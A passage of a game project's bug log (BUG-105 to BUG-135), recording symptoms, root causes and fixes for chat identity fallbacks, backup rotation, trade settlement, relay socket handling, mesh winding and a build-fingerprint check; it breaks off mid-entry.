ellipses with crisp outlines. The cause was not the aurora. The scene rendered
straight into the 8-bit display format, each pass tonemapped in its own shader,
and nothing dithered before the 8-bit write, so any slow dark gradient (the
night sky, the atmosphere's limb and twilight falloff, dusk terrain, fog)
quantised into flat bands one display code apart, which the eye reads as hard
edges. v0.1331.21 dithered the aurora alone (`srgb_dither`) as a stopgap.

Fixed by the HDR scene target (`docs/design/hdr-scene-target.md`): every pass
draws into an `Rgba16Float` target (increment 3), and the present pass adds ONE
triangular dither before the 8-bit write (increment 4), replacing the aurora's
own and `srgb_dither`. Measured in one boot per vantage (section 7 of the
design doc): the mean run of one identical code in the dark parts fell at every
banding vantage (aurora-over-land-dark 7.1 to 2.3 pixels, night-horizon 4.8 to
1.8, shore-dawn 2.6 to 1.7), the share of dark pixels in long flat runs fell
from 53 to 10 %, 70 to 27 % and 54 to 9 % there, and the means and the aurora
comb held. GPU test `the_dither_breaks_every_band_of_a_dark_ramp_and_keeps_the_mean`
guards the ramp; `scripts/band-census.js` is the measure.

## BUG-105: the HUD's Air bar warned on breathable open air (FIXED v0.1420.0)

**Symptom:** standing on Earth's ground, the HUD showed a yellow "Air" bar at
full, as if the air were running out. Found by the first rig capture of a
player on foot (`planet-open-noon-walk`, 2026-09-28): every earlier capture
was taken in fly mode, which suspends survival and shows the indoor line.

**Root cause:** `hud::vital_rows` showed the Air row, in warning colour,
whenever the player was not sealed, a rule written when "outside" always
meant vacuum. Since open air became breathable on a world with breathable
air (artificial-planet increment 4), "outside" and "cannot breathe" are no
longer the same thing, and the row kept the old meaning.

**Fix:** `GuiVitals.breathing` carries the survival context's `oxygenated`,
and the row keys on it: shown even at full only while the air cannot be
breathed; in breathable open air only when the player is short of breath.
Test `vital_rows_show_what_needs_attention` gained the breathable-ground
case, seen red by keying the row on `sealed` again.

## BUG-106: web chat refused to connect on phones without WebCrypto Ed25519 (FIXED v0.1435.2)

**Symptom:** a user in Nigeria (2026-09-30), on an Android phone, got
"Post-quantum identity could not be initialized. This client cannot connect
without it" on united-humanity.us/chat, every time. Hardware was not the
cause.

**Root cause:** the chat identity is a 32-byte seed (Dilithium3 and Kyber768
derive from it), but the seed was only ever kept inside a WebCrypto Ed25519
key. WebCrypto Ed25519 is on by default only from Chrome 137 (2025), and
many phones run an older Chrome or a Chromium browser built on one. There
`getOrCreateIdentity` fell back to a key with no private half, and
`attachPqIdentity` refused at its first check. The PQ library itself needs
only Chrome 85 (it uses `||=`), so every Chrome from 85 to 136 was shut out
by this alone.

**Fix:** a SEED-ONLY identity (`web/chat/crypto.js`): where Ed25519 is
missing the seed is held directly and saved in the same PKCS8 backup the
Ed25519 path reads, and `restoreKeyFromLocalStorage` works out the public
key when a backup has none, so a browser that later gains Ed25519 keeps the
same identity. Every seed read goes through `identitySeed()`: the PQ
derivation, recovery phrase, backups, passphrase wrap, sync key and contact
card. Checked in the browser pane with Ed25519 switched off: connects with no
alert; the same Dilithium key after "updating" to Ed25519; the same key
restored from the recovery phrase and from a backup file on both kinds of
browser. Also fixed on the way: importing any backup made since the PQ
cutover failed (it demanded a 64-character public key; those carry the
3,904-character Dilithium one), and the unused `ed25519PublicKeyHex` field
could be overwritten with the Dilithium key when setup ran twice. Lost
without Ed25519: the Solana wallet's public key only.

## BUG-107: the off-box backup copied the same 24 August file for 39 days (FIXED v0.1436.0)

**Symptom:** none visible: `backup-pull.log` said "pulled OK" every run.
Found by the week-plan survey (2026-10-02) and confirmed: all 60 copies in
%USERPROFILE%\HumanityBackups were byte-identical, the 24 August state.

**Root cause:** since 2026-08-24 the VPS seals every 30-minute snapshot to
`relay-<ts>.db.aes` and deletes the plain copy, but
`scripts/backup-relay-from-vps.ps1` still listed only `relay-*.db`, so it
kept finding the last plain file (the VPS keeps 15 plain ones forever because
no new ones arrive to push them out). Its only check was a valid SQLite
header, which the stale file passes: a check that could not fail.

**Fix:** pull the newest stamped `.db.aes`, check the `Salted__` header,
and FAIL loudly (non-zero exit, ERROR in the log) when the newest VPS snapshot
is over 2 h old or stamped in the future (exit 7), when the copy's SHA-256
differs from the VPS file's (a pull taken mid-seal, exit 8), or when it is
byte-identical to the previous pull (exit 6). Each failure was produced on
purpose before trusting it; a real run then pulled a current snapshot whose
hash matches the VPS. The old plain copies (15 on the VPS from 23 and 24
August, 60 stale local ones) were deleted on 2026-10-02 at the operator's word,
the VPS ones with shred.
**Still needed, operator only:** a copy of `/opt/Humanity/data/backup.key`
off the VPS; without it no pulled backup can be opened.

## BUG-108: a Settings button could replace a person's identity in one click (FIXED v0.1436.0)

**Symptom:** web Settings > View Recovery Phrase, when it could not show the
words, offered "Rotate Key", promising a "dual-signature certificate" would
carry profile and messages over. One click made a brand-new identity,
overwrote the stored one and reloaded; the old recovery phrase no longer
matched and the relay refused the saved name.

**Root cause:** the overlay was written for old non-extractable keys, the
promise has been false since 2026-03-25 (the certificate step was removed)
and the relay's rotation route since v0.265.0. It also appeared for HEALTHY
identities whenever the BIP39 word list failed to load.

**Fix:** the button and its handler are gone. The page now says why the
phrase cannot be shown (the word list or the identity tools did not load:
reload; or this browser holds no recovery phrase: use the restore actions)
and changes nothing. Checked in the browser pane on all three paths. The
recovery phrase also lost its seedling icons for a key (CLAUDE.md, account
words).

## BUG-109: the main Windows download had no models or textures (FIXED v0.1436.0)

**Symptom:** a new Windows player got machines drawn as boxes and flat
ground, with no warning.

**Root cause:** `web/pages/download.html` picked `HumanityOS-windows-x64.exe`
(75 MB, the program alone, which exists for the updater) instead of the zip
(about 385 MB) that carries models, textures and data. Mac and Linux already
picked their zip.

**Fix:** the Windows button now prefers the zip (the exe only as a fallback
for old releases), the Windows card says to Extract All and not to run the
exe from inside the zip, and the sizes are current. Checked in the browser
pane: the button resolves to the v0.1435.2 zip.

## BUG-110: upvoting a bug on the website failed for everyone (FIXED v0.1436.0)

**Symptom:** "You need to be logged in", signed in or not.

**Root cause:** since 2026-09-06 the relay requires a Dilithium-signed vote
(`voter_key`, `timestamp`, `sig` over `bug_vote\n<ts>`), but
`web/pages/bugs-app.js` sent only `voter_key`, from a key the page never
had.

**Fix:** `bugs.html` loads `/chat/pq.js` and `/shared/pq-relay-auth.js`, and
the vote is signed with `getPqSignedAuth('bug_vote')`, which reads the
recovery-phrase backup without needing WebCrypto Ed25519 (so it also works on
the BUG-106 phones). The shape was checked against the relay's own
verification code.

## BUG-111: the website's Tasks page never signed in on its live socket (FIXED v0.1436.0)

**Symptom:** creating a task timed out; status, priority and assignee
changes showed on screen but never reached the server.

**Root cause:** `web/pages/tasks-app.js` identified with the old Ed25519 key
and had no answer to the relay's Dilithium identify challenge, so the relay
never bound the socket and dropped everything it sent.

**Fix:** the page identifies with the Dilithium identity from the recovery-
phrase backup and answers the challenge; its local-only test votes are
labelled as local and no longer carry a decorative Ed25519 signature.

## BUG-112: closing one of two tabs signed the person out everywhere (FIXED v0.1436.0)

**Symptom:** with web Chat (or the desktop app) and another page signed in
as the same person, closing the NEWER one ran the full departure: the person
showed as left, was dropped from voice, and their game connection went to
the link-dead grace period, while the other stayed open. Fixing BUG-111 would
have made this happen every time someone closed the Tasks board.

**Root cause:** the relay keeps one registration per identity, owned by the
newest socket, and ran its departure cleanup whenever that socket closed.

**Fix:** `RelayState::live_conns` counts every signed-in socket per
identity. Closing one that is not the last hands the registration to a
socket still open and tidies nothing else; a second socket for someone
already here is not announced as a new arrival; and a socket that signs in
without its DM key is announced with the key on file (web Chat also keeps a
known key over an empty one), so no open Chat loses the ability to send them
DMs. Test `closing_one_of_two_sockets_keeps_the_person_signed_in` runs the
real relay and the real handshake; seen red without the fix.

## BUG-113: desktop trades never moved items, and the Trade page never listed any (FIXED v0.1437.0)

**Symptom:** a finished trade changed nothing in the desktop backpack; the
desktop Trade page always said "No trades"; raw `__trade_data__:{...}` lines
appeared in chat. Found by the review of v0.1428.0 to v0.1436.0.

**Root cause:** the relay sends every private message as `type: "system"`
(relay.rs, the send loop), but the desktop client handled the trade wrappers
only in its `"private"` arm, which never runs. The v0.1433.0 tests called
`settle_completed` directly, so they could not see it: a check that could
not fail.

**Fix:** one router, `trade::route_trade_frame`, called from both arms, and
a test that feeds the frame the client really receives (a serialized
`RelayMessage::System` around a real `TradeData`), seen red.

## BUG-114: confirming a trade did not hold the offered items (FIXED v0.1437.0)

**Symptom:** after confirming, a player could use or store the offered items;
when the trade completed the partner still received them, and the giver was
told they "left your backpack".

**Fix (client side; true escrow needs server-held inventories):** every
frame, with the page open or not, a confirmed offer the backpack no longer
covers is re-sent, which makes the relay clear both confirmations, and the
player is told why. Settling takes only what the backpack still holds and
says so honestly; the inventory step reports a shortfall instead of
ignoring it.

## BUG-115: a player away when a trade completed never settled their side (FIXED v0.1437.0)

**Symptom:** the completion notice is sent once; a player offline or
reconnecting missed it, and nothing settled their side later.

**Fix:** a trade settles whenever a completed record reaches the client (a
trade update, the trade list, or the notice); settled ids are kept with the
save (`TradeSettlements`, `WorldSave.settled_trades`); the list is requested
once per connection, page open or not. A second review found that a trade
settled at the main menu was lost when Play then loaded the save: every
frame now settles any completed trade the loaded world does not know, sized
against the loaded backpack, announced once. On a server with the game
switched off, the automatic request's refusal is no longer printed in chat.
Known gap: settled ids live per save, so a completed trade can replay into
another home of the same identity.

## BUG-116: quitting the game with a web tab open left the avatar and the voice seat behind (FIXED v0.1437.0)

**Symptom:** a regression from BUG-112: the game and voice departures waited
for the identity's LAST socket, so quitting the desktop game while web Chat
stayed open left the avatar in the shared world and the person in voice.

**Fix:** the relay records which socket holds the game seat and which holds
the voice seat (`LiveConns`, `relay/handlers/live_conns.rs`) and gives those
up when THAT socket closes. Because a reconnecting voice client's new socket
signs in before the old one is noticed closed, both clients now re-send
their voice join once the new socket is accepted, and the relay moves the
seat to it without a leave and join; the departure is decided under the
voice lock so a re-join cannot slip between. Real-relay tests for each case,
seen red.

## BUG-117: a socket that signed in without a name showed the person as "Anonymous", or under an old name (FIXED v0.1437.0)

**Symptom:** the web Tasks tab signs in without a name; the person showed
nameless to others. The first fix fell back to the oldest name a key ever
registered (undoing renames), and the second trusted the member row even for
a revoked device, which would have let a revoked laptop come back as its old
owner's name.

**Fix:** a nameless socket keeps the live registration's name, or the
person's current name: the member row's name only while that name is still
registered to the key, else the newest registered name (`Storage::
current_name_for_key`). Status text is cleared on disconnect under the name
the session used. Tests for a rename and a revoked device, seen red.

## BUG-118: the clip maker left the game running after Ctrl+C (FIXED v0.1437.0)

**Fix:** `scripts/make-clips.js` kills the game's process tree on Ctrl+C,
Ctrl+Break or a closed console (exit 130), notices the game exiting
mid-shot, and cancels a shot it gives up on (`debug/record_cancel.json`, which
finishes the file cleanly). A second record request is refused without
touching the running one's done file; ffmpeg's own error text is kept; clips
are tagged and converted as BT.709. Tests in `scripts/tests/make-clips.test.js`
(in `just rig-tests`).

## BUG-119: stall roofs and machine ducts were see-through from below (FIXED v0.1437.0)

**Root cause:** a raised part skipped its underside whenever ANY part ended at
its height, so a roof on posts and a duct on its riser lost theirs.

**Fix:** an underside is skipped only when the part beneath covers this one's
whole footprint (a machine on its plinth). Also: a narrow stall or cradle
footprint could panic (`f32::clamp` with min above max), and the
faces-point-out test now checks each face points away from the box centre.

## BUG-120: other players' heads sat inside their bodies, and the figure floated (FIXED v0.1437.0)

**Fix:** `net_route::remote_figure_parts` builds the figure up from the floor
under the eye: the body box from the feet to the shoulders, the head on top,
the hair over the head, all scaled by the player's height. lib.rs builds the
meshes from the same constants. (The crew figures still have the old fault:
see PRIORITIES.)

## BUG-121: a long server message could crash the desktop app (FIXED v0.1437.0)

**Root cause:** a debug preview cut every system message at byte 300
(`&raw[..300]`), which panics when byte 300 falls inside a multi-byte
character (an accented name, an emoji). Found by the trades fix agent.

**Fix:** cut at a character boundary (`frame_ws_poll::clip`); test seen red
with the old slicing.

## BUG-122: the 30-minute VPS backup stopped pruning, so sealed copies piled up (FIXED v0.1439.0)

**Symptom:** `humanity-backup-db.service` showed failed (status 2) every run
from 2026-10-03 04:14Z, and `/opt/Humanity/backups` grew past its 15-copy cap
(16, then 17, about 48 more a day). Each snapshot was still written and sealed.

**Root cause:** the script runs under `set -euo pipefail` and pruned with
`ls -1t relay-*.db | tail -n +16 | xargs rm`. When the last plain
pre-encryption copy was deleted (2026-10-02, at the operator's word), that ls
matched nothing, exited 2, and ended the script before the `.db.aes` line.
Caused by our own cleanup: deleting the last file a glob matches broke a
script that assumed one would always exist.

**Fix:** rotation through a `rotate_keep` function using `find`, which never
fails on no match; the count can be set with `HUMANITY_DB_BACKUP_ROTATE_KEEP`
(default 15). `scripts/tests/backup-rotate.test.js` (in `just rig-tests`) runs
the function under the script's shell options in a folder of sealed copies only,
and runs the old line there as a control that must fail.

## BUG-123: the relay's 6-hourly snapshot, and the mail expiry with it, restarted at every deploy (FIXED v0.1439.0)

**Symptom:** on a server deployed more often than every 6 hours the relay
took no snapshot of its own (`data/backups/*.db.enc`, the only copies its
crash recovery reads) and never ran the expiry pass that shares the loop:
sealed mail past its TTL and public messages past the retention window stayed.

**Root cause:** the loop slept a flat 6 hours from every start.

**Fix:** the first pass is due when the newest existing snapshot turns 6 hours
old (at least 2 minutes after start; at once if there is none),
`storage::backups::first_snapshot_wait`; test seen red.

## BUG-124: the in-app backup status and list showed no backups, and "Back up now" left a readable copy (FIXED v0.1439.0)

**Symptom:** after the old plain copies were deleted, the Relay Control "Last
backup" row and the Backups panel showed nothing, though 16 sealed copies
existed; `provision-vps.sh` would have failed its "a backup was written" check
on a fresh server. The "Back up now" button wrote `manual-<ts>.db` in the clear,
and nothing ever rotated it.

**Fix:** `storage::backups::is_backup_file` counts `.db`, `.db.aes` and
`.db.enc` for the panel and the status row; provision checks `relay-*.db*`; the
button seals its snapshot to `manual-<ts>.db.enc` with the key beside the live
database and removes the plain copy. Tests seen red.

## BUG-125: other players moved in stop-go steps and froze on any late update (FIXED v0.1440.0)

**Symptom:** another player's figure jerked forward in small steps instead of
walking, and stood still whenever an update came late.

**Root cause:** `src/net/sync.rs` eased each received position in and out over
50 ms (`smooth_step`), so the figure stopped and started on every update, and
the desktop always sent a velocity of zero, so there was nothing to carry the
figure across a late one.

**Fix:** snapshot interpolation, the way real-time games draw other players.
Each update carries the sender's own steady clock in `timestamp` (seconds,
real time; 0 means none) and its real velocity. The receiver keeps a short
buffer per player, places updates on the sender's clock plus a learned offset,
draws each player `INTERP_DELAY_S` in the past at constant speed between the
two updates around that moment, walks on along the last velocity for at most
0.25 s when the buffer runs dry, blends back without a jump, and snaps
teleports. On leaving the world view (a menu) one standing-still update goes
out, so the figure does not walk on and park. Two critics' reviews shaped it:
the first build only held a steady speed at exactly 15 updates a second (the
desktop really sends every 4 or 5 frames: 2.4 to 6.8 m/s); the second stamped
the capped frame step, so a sender in a heavy scene (131 ms frames) stalled on
everyone's screen. Both are tests now (12 Hz, 30 fps, the real 4-or-5-frame
pattern, a 131 ms sender, a stall burst, a pre-join backlog, our own 300 ms
frame), each seen red.

## BUG-126: leaving the shared world on purpose, or being banned from it, left the figure standing for 90 s (FIXED v0.1440.0)

**Symptom:** a player who stepped out of the shared world (solo mode) stayed
frozen in it on everyone's screen for the reconnect grace; a banned player
stayed too, and their movement kept reaching everyone for those 90 s.

**Root cause:** `handle_game_leave` and `handle_game_ban` both used
`handle_game_disconnect`, the dropped-connection path, which holds a player's
place for the grace.

**Fix:** both call `despawn_player_now`; the grace is for dropped sockets
only. Real-relay tests for a leave against a drop, and for a ban, seen red.
Found by the scripted second player.

## BUG-127: another player's hair drew across their face, and the crew's heads sat inside their bodies (FIXED v0.1442.0)

**Symptom:** in the co-presence rig's screenshots (2026-10-03) another
player's hair cap showed as a dark band across the face; the amber crew
figures still had the head-inside-body fault BUG-120 fixed for players.

**Root cause:** the engine's sphere mesh (`Mesh::sphere`,
`src/renderer/mesh.rs:436`) is wound inside out, `[a, b, a+1]`, so the
opaque pipeline (counter-clockwise front faces, back faces culled) drew the
FAR inside of the head and the hair, and the hair's near side vanished. The
crew built their own fixed-offset body and head.

**Fix:** figures use their own outward-wound head mesh
(`net_route::figure_head_mesh_data`), the hair sits over the top and back of
the head and turns with the player's facing, and the crew are built by
`crew_figure_parts` from the same constants as players. Tests seen red; the
rig's screenshots show the face and the crew standing on the floor.

## BUG-128: the engine's sphere mesh is inside out (FIXED v0.1445.0, found 2026-10-03)

`Mesh::sphere` (`src/renderer/mesh.rs:436`) emits triangles as
`[a, b, a+1]`, which face inward; the opaque pipeline culls back faces, so
every sphere drawn with it shows its far inside instead of its outside. The
figures work around it (BUG-127). Eight other callers still draw it inside
out: `src/engine/home_meshes.rs:306` and `:1952`, `src/engine/world_load.rs:60`
(your own avatar's head) and `:1215`, and `src/lib.rs` around 7826, 8132,
8245 and 8978. The right fix is the one-line index swap in `Mesh::sphere`,
then a look at each caller (some may have been tuned to the inside view),
proven on the rig.

**Fixed (v0.1445.0):** the sphere's rows run DOWN from the north pole, and
its index pattern had been copied from the open cylinder, whose rings run UP,
so every triangle faced in (352 of 352 at 12 x 16). `Mesh::sphere` now emits
`[a, a+1, b, a+1, b+1, b]`. No caller had compensated (no negative scale, no
reversed culling), so nothing double-flips. The same mistake was found and
fixed in six more shapes: `hologram::sphere_mesh` (the orrery planets and the
HOME blip, now just `Mesh::sphere`), the pin marker's head and cone stem, the
orbit-ring tube, the pyramid's base, and the plant fruit sphere and cone (which
`tri` also LIT from inside, since it takes each face's normal from its
winding). The BUG-127 duplicate head mesh in `net_route.rs` now calls
`Mesh::sphere_data`. Every generator in `mesh.rs` is covered by
`every_generator_here_is_wound_to_face_its_normals`, the fruit by
`fruit_spheres_and_cones_face_out`, each seen red on the old orders. The
operator's v0.622 "inverted normals" report about the pipe flow beads was very
likely this bug.

## BUG-129: the player's game save had no backups, and a crash mid-save could destroy it (FIXED v0.1442.0)

**Symptom:** none yet, which is the point: `saves/offline_home.json` (and
the auto and named saves) was a single file rewritten in place with
`std::fs::write`, which empties the file before writing, and CLAUDE.md
promised a `backups/` folder that nothing wrote. Found 2026-10-02.

**Fix:** every save is written to a temp file, flushed and renamed over the
real one, so a crash leaves the previous save whole. Before a save is
overwritten, its previous version is kept under `backups/saves/<slot>/`: the
newest 10, at most one every 15 minutes, never a copy already held (so
"Snapshot now" clicks and stepping back through restores cannot push history
out), with the spacing measured from copies not stamped in the future (a
clock set back cannot switch it off). Settings > Data lists the copies with
Restore (two clicks), which first keeps what it replaces; saves are held
until the restored home is loaded, and with "Start every session from the
default home" on it says plainly that only the character is loaded. Tests for
each case, seen red; reviewed twice.

## BUG-130: "Back up now" copies were never pruned (FIXED v0.1442.0)

**Fix:** the relay keeps the newest 10 manual copies by stamp
(`MANUAL_BACKUPS_KEPT`), tells the admin in its reply which copy it removed,
skips pruning on a press when a copy is stamped in the future (a clock that
went back), and the retention document now lists manual copies (capped by
count, not age). Removing a single copy in-app is logged in
docs/design/in-app-ops.md.

## BUG-131: a combined verify hung for hours on one library test (MITIGATED v0.1442.0)

**Symptom:** the night of 2026-10-02 to 10-03, `just verify`'s library test
run sat for hours with the test binary alive and no output; the night's
release waited behind it until the operator asked in the morning. The same
suite then passed 2665/2665 in 152 s.

**Cause:** not proven. The one test the rerun reported running past 60 s
was `renderer::billboard_bake::tests::cluster_sprites_carry_real_per_leaf_colour_variation`
(it bakes sprites, slow but finished). During the hang, rigs booted the game
on the same GPU, so a test that asks for a GPU device stalling behind them is
the leading suspect, not a confirmed one.

**Mitigation:** `just verify` runs the library tests under a 40-minute
time limit and fails with a message pointing at the "running for over 60
seconds" lines, so a hang costs at most 40 minutes. The orchestrator's own
lesson: give every long background step a time limit and check it, rather
than waiting on a notification that may never come.

## BUG-132: probe-sweep's station vantages park the camera in space (FIXED v0.1444.0, found 2026-10-03)

**Symptom:** `home-overview-noon` (and every vantage using the camera
request's `{"station":"home","pose":...}`) captured empty space on
v0.1441.0 and v0.1442.0 alike; the same vantage had captured the home at
04:13 and 12:32 the same day.

**What the log shows:** probe-sweep's warm-up flies the camera to Earth
(lat 23, lon 13, 50 m) and sets the clock; the station request then sets
`ship_world_pos = station_world_pos` and `station_ride = true` but computes
`position = pose + state.station_off` from the PREVIOUS frame's offset,
taken while the camera was still at Earth ("parked aboard the home station
at pose Vec3(32629394.0, -2489632.5, -26913838.0)"). The request's own time
jump also moves the station between frames (the second pass landed at
(270, 26, -1230) m, not the pose). Whether a run lands is timing, which is
why the earlier runs looked fine.

**Fix to make:** in the station verb, compute the pose in the home frame
with the offset of the frame it is riding from (zero once `station_ride` is
set) and apply the clock jump before placing the camera; and make
probe-sweep CHECK that `camera_done.position` equals the requested pose
inside the home, failing the vantage when it does not (today the capture is
"ok" whatever it shows).

**Fixed (v0.1444.0):** `src/engine/ipc.rs` places the camera with the
offset of the station frame it now rides (`station_park_render_pos`), and
`advance_station_park` writes `camera_done` a frame or two later, once the
camera has ridden through the requested clock change, with the MEASURED
home-frame position, `error_m`, `yaw_pitch`, `station_ride` and
`clock_settled`. probe-sweep judges every station park
(`scripts/lib/station-park-check.js`) and fails the vantage when the camera
is not on its pose, not riding, or facing the wrong way; a park without a
pose (the default view, or a screen) is judged against the look the engine
reported choosing. `screenshot_done` carries `camera_home` too. The vantage
order in `tests/visual/vantages.json` now puts a station view straight after
a planet view, the order that exposed the bug, and a rig test pins that.

## BUG-133: the freshness gate passes a binary built from a different tree (FIXED v0.1446.0, found 2026-10-03)

**Symptom:** `scripts/check-fresh-exe.js`, which every rig runs before it
boots ("is this binary actually the build I am about to make claims about?"),
judges by file dates only: the exe must be newer than every compiled-in source
file. A binary built from a DIFFERENT tree after those files were last edited
passes. Shown 2026-10-03: the v0.1444.0 archive (main, increment 1a code)
passed the ship-homes-1b worktree's check with "PASS: the binary under test is
the current build", although it contains none of 1b. That was used on purpose
for a red run (the 1b rig against a 1a build, which failed `camera_in_p2` as it
should), but the same path lets a wrong binary pass a green one: a build from
main tested in a worktree, or the reverse, whenever its date happens to be
newer.

**Fix to make:** stamp a fingerprint of the compiled-in sources into the exe at
build time and have the gate compare it with the tree it is run from, refusing
on a mismatch; keep an explicit flag for a deliberate other-build run (a red
check), recorded in the rig's manifest.

**Fixed (v0.1446.0):** build.rs hashes every compiled-in source
(FINGERPRINT_INPUTS: src, assets/shaders, Cargo.toml, Cargo.lock, build.rs;
CRLF folded to LF, so line endings do not matter) into a stamp the exe
carries (src/main.rs, include_str! from OUT_DIR); check-fresh-exe.js rehashes
the tree and refuses on no stamp or any mismatch, naming the differing files.
File dates no longer decide anything. --allow-other-build "<reason>" runs a
deliberate other build and the rigs record it as other_build in their
manifests. 24 gate tests, red on the old gate (the BUG-133 case itself:
"PASS: the binary under test is the current build" for another tree's exe).
Side effect: build.rs now declares rerun-if-changed, so a docs or web edit no
longer recompiles the whole crate. v0.1446.1: `just check-delivery` (and the DELIVERY row of
`just brief`) answers "does the taskbar exe hold this tree's code" from the
same fingerprint, still ignoring the live PBR shaders and the version files.

**The three gaps left open, closed (2026-10-03, follow-up):**
1. *Every script that boots the game gates it.* probe-sweep (and so
   verify-runtime's sweep, which now forwards --allow-other-build), photograph-home,
   make-clips and boot-timing run runFreshGate before they touch their rig, and
   record `binary` (and `other_build` for a deliberate other-build run) in
   their manifests, like the verify-* rigs. An archive or another worktree's
   exe needs --allow-other-build "<why>". `just probe-sweep` and `just clips`
   pass their arguments with positional-arguments so a quoted reason arrives
   whole. `just launch`/`just play` (scripts/archive-build.js) stay ungated on
   purpose: they boot an archive for the operator to play and verify nothing.
2. *The binary that boots is the one checked.* The gate records the SHA-256 of
   the bytes it judged; after copying the exe into its rig every rig calls
   requireBootCopy, which refuses (nothing booted) unless the copy is
   byte-identical, and the throwaway relay does the same with expectSha256.
   find_newer_exe had no switch; it now returns at once when
   HUMANITY_NO_HANDOFF is set (every rig and `just launch-bg` set it) or a
   portable.txt sits beside the exe (every rig writes one, and a portable
   instance handed to an exe elsewhere would also leave its own storage):
   release_update::handoff_block_reason, unit-tested. probe-sweep also reports
   a game that exits before boot finishes as such (code 0 that early is a
   hand-off by a build from before the switch) instead of a 3-minute timeout.
3. *Compiled-in files.* scripts/lib/compiled-in.js finds every
   include_str!/include_bytes! in src/, follows the bytes to every reader, and
   classifies each target: fingerprinted, the stamp, test-only, data read
   disk-first (every read sits in a fn that reads the disk first, or is a
   reviewed fallback on FALLBACK_SITES), or allowlisted with a reason;
   scripts/tests/compiled-in.test.js fails on anything else (red first on 26
   files). The 18 compiled-in-only files that change behaviour (the nine
   ship-structure registries in data/blueprints, light types, LOD categories,
   conduits, reactions, the performance budget, the UI font, the release
   signing keys, the Accord text, the window icon) and assets/icon.ico went
   into FINGERPRINT_INPUTS: 580 files, 19.0 MB, build script about 0.95 s
   before; 599 files after (the timing is in the commit). Seven embedded-only
   reads of data that is otherwise disk-first were made disk-first instead,
   so editing items.csv, item_profiles.ron, food_system.ron, the star
   catalogs or harvest_windows.ron still needs no rebuild: the inventory's
   item details, its Eat and Drink buttons, the Maps page's stars, and the
   self-sufficiency figure had each been ignoring the data folder.

**What a review of that follow-up found, and fixed (2026-10-03):**
1. *A vendored crate was compiled in but not fingerprinted.* Cargo.toml's
   `[patch.crates-io] rav1d = { path = "vendor/rav1d" }` (the BUG-093 decoder)
   compiles 73 files from vendor/, and Cargo.lock holds no hash for a path
   dependency, so an edit there left the stamp saying "current". `vendor` is
   now in FINGERPRINT_INPUTS, and compiled-in.js reads Cargo.toml: every
   `path = ".."` / `build = ".."` there, and every `#[path]` module in src/,
   must sit under an input.
2. *A data file that fails to parse was masked by the old built-in copy.*
   Disk-first loaders fall back to the copy built into the exe when the disk
   file is missing or does not parse (ground/materials.ron, the garden tables,
   the AssetManager helpers...). The gate passed (data/ is not stamped), the
   rig was green, and the next build would embed the broken file and behave
   differently (materials.ron panics at its expect). Every fallback now logs
   one marker line, `embedded_data::note_builtin_copy` ("[built-in data
   copy]"), and compiled-in.js only counts a read as disk-first when its fn
   reads the disk BEFORE it and calls the note naming that same file, so a new
   silent fallback fails the test (that also closes the review's third point:
   an unrelated `.exists()` in the same fn no longer counts, and a grouped,
   aliased or glob import of a const, or a qualified read through an inline
   module, is followed; a `pub use` re-export is refused). Every rig fails a
   run whose run.log (and relay log) holds the marker: BUILT-IN DATA
   (scripts/lib/game-launch.js builtinDataLines; the marker is pinned to the
   Rust const by a test). Seen on a real boot: with a line of junk appended
   to materials.ron, the gate still passed and the sweep captured 1/1 with no
   panic, and it now exits 2 with "BUILT-IN DATA ... data/ground/materials.ron:
   it does not parse (186:1: Non-whitespace trailing characters)"; with the
   file intact the same exe captures 1/1 with built-in data=0.
3. *Throwaway relays never saw the tree's data/.* The relay reads data/
   relative to its working folder, and the throwaway's folder held only
   server-config.json, so crew.ron and room_equipment.ron came from the
   built-in copies and chores.ron and market/categories.json (no built-in
   copy) were simply absent. `mirrorData` now puts the tree's data/ in the
   relay's folder (files up to 1 MiB copied, larger ones hard-linked, never
   the relay's own names or the tree's server-config.json); verify-live-screen's
   relay folder gets the same.
4. *An older build could still hand off.* Only builds with this fix honour
   HUMANITY_NO_HANDOFF, and only probe-sweep noticed an early exit. Every rig
   now starts the game through `spawnGame` (scripts/lib/game-launch.js), which
   checks the copy against the judged bytes immediately before it spawns, sets
   HUMANITY_NO_HANDOFF, and, on an exit the rig did not ask for, finds any
   HumanityOS process the game started (by parent process id, which Windows
   keeps after the parent exits), stops it and names it in the failure.
5. *probe-sweep gated, then waited for the machine, then copied:* a sweep that
   waited for a cargo build of the same exe always ended in "BOOT COPY
   CHANGED". After a real wait it now gates again.
6. *A relay with no judged hash skipped the copy check silently;*
   startRelay now requires expectSha256.
7. *The documented manual boot skipped the gate and the hand-off switch:*
   CLAUDE.md and the runtime-verifier agent now say `just launch-bg`.
8. *Weak test:* rig-boot.test.js only checked that the right words appeared in
   each rig. The order now lives in spawnGame (tested by running it), each rig
   may start the game only through it, and every rig is run on an unstamped
   file to show it refuses on the gate before it copies anything.
Not changed, on purpose: an installed copy reads its extracted data/, which is
never refreshed after an update; the seven reads made disk-first above now
agree with the rest of their files' readers, which already did that. Nobody
has an installed copy yet; refreshing extracted data is its own job.

## BUG-134: a Library rebuild that dies part-way leaves data/library half-written (FIXED v0.1447.1, found 2026-10-03)

**Symptom:** twice in one evening, the first `node scripts/build-library.js`
after a merge died with only "Node.js v24.13.1" visible, and git then showed 72
shipped guides changed by 703 lines (ignoring line endings). A second run was
clean. Committing after the first run would have shipped a mix of new and old
copies with a stale search index.

**Cause:** the script rewrites about 145 files in passes (copy each doc,
rewrite its links, write the indexes) with plain synchronous writes, so any
error in the middle leaves the passes before it applied and the ones after it
not. Caught on a loop of runs: `Error: UNKNOWN: unknown error, open
'C:\Humanity\data\library\search-index.json'` on 1 run in 4, a Windows sharing
violation (Node reports some as UNKNOWN rather than EBUSY) while something held
the 4 MB index a previous run had just written.

**Fix:** every write retries a short lock (EBUSY, EPERM, EACCES, UNKNOWN; 8
tries, 150 ms apart), and a run that still fails prints the error and says
plainly that data/library/ may be half-written and must not be committed until
a rerun finishes. Checked with a simulated two-time lock (recovers) and a
permanent one (fails loudly, exit 1); then 30 real runs, 0 failures.

## BUG-135: after erasing your account, the app reconnects and recreates it without being asked (FIXED v0.1449.0, found 2026-10-03)

**Symptom (found by the final review of ship-homes increment 1b, read from the
code, not yet seen in a running game):** erasing your account (Settings, the
relay's account_delete) removes your name, plot, game progress and the rest, but
the app stays connected to that server. Three paths then recreate data the
person just asked to erase, without them choosing to come back:
- an automatic reconnect (a relay restart, which every deploy causes, or a
  network drop) identifies again, which registers the name again
  (src/relay/relay.rs ~2844), clears the game's refusal on the fresh connection
  (src/engine/home_plot.rs ~445), and the join gate joins and claims a new plot;
- an erase made BEFORE entering the world (chat connects on the main menu) sends
